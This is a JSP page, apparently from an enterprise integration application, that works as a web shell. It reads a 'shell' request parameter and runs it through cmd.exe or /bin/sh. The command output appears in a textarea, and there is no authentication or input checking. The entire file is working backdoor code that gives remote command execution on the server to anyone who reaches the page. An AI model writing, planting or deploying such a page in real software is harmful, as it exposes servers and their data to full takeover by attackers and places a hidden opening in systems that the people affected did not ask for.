<%@ page language="java" contentType="text/html; charset=utf-8"%>
<%@ page import="java.io.*, 
java.util.*
,com.eactive.eai.adapter.socket2.common.Env
"%>
<%!

	class StreamCmd extends Thread
	{
	    InputStream is;
	    StringBuffer sb ;
	    public StreamCmd(InputStream is) {
	        this.is = is;
	        sb = new StringBuffer();
	    }

	    public void run()
	    {
	        try {
	            InputStreamReader isr = new InputStreamReader(is);
	            BufferedReader br = new BufferedReader(isr);
		    	String line = "";
		        while ((line = br.readLine()) != null) {
		            sb.append( line + "\n");
		        }        
	        } catch (IOException ioe) {
	        	ioe.printStackTrace();
	        }
	    }
	    public String getData(){
	    	return sb.toString();
	    }
	}	
%>


<%
	response.setHeader("Pragma", "No-cache");
	response.setHeader("Cache-Control", "no-cache");
	response.setHeader("Expires", "0");
%>
<%
	String shell = request.getParameter("shell");
    String result = null;
	if (shell != null && shell.trim().length() > 0){
		String[] command = null;
		if(Env.isWindows()){
			command = new String[]{"cmd.exe","/c",shell};
        }else{
			command = new String[]{"/bin/sh","-c",shell};
        }
        try {
  			Runtime runtime = Runtime.getRuntime();
		    Process process = runtime.exec(command);

		    StreamCmd cmd = new StreamCmd(process.getInputStream());
		    StreamCmd cmdErr = new StreamCmd(process.getErrorStream());
		    cmd.start();
		    cmdErr.start();
		    while (true) {
		        if (!cmd.isAlive() && !cmdErr.isAlive()) { 
		        	process.waitFor();
		        	result = cmd.getData();
		            break;
		        }
		    }	
            
        } catch (Exception e) {
            System.out.println(e.getMessage());
        }
    }

 %>
 <html>
 
 	<form action="" >
 		cmd<input type=input name=shell value="" size=100>
 		<input type="submit" value="submit" />
 	</form>
 	result <textarea rows="" cols="" name="result" style="width: 100%;height:250px" readonly><%=result%></textarea><br>
 </html>
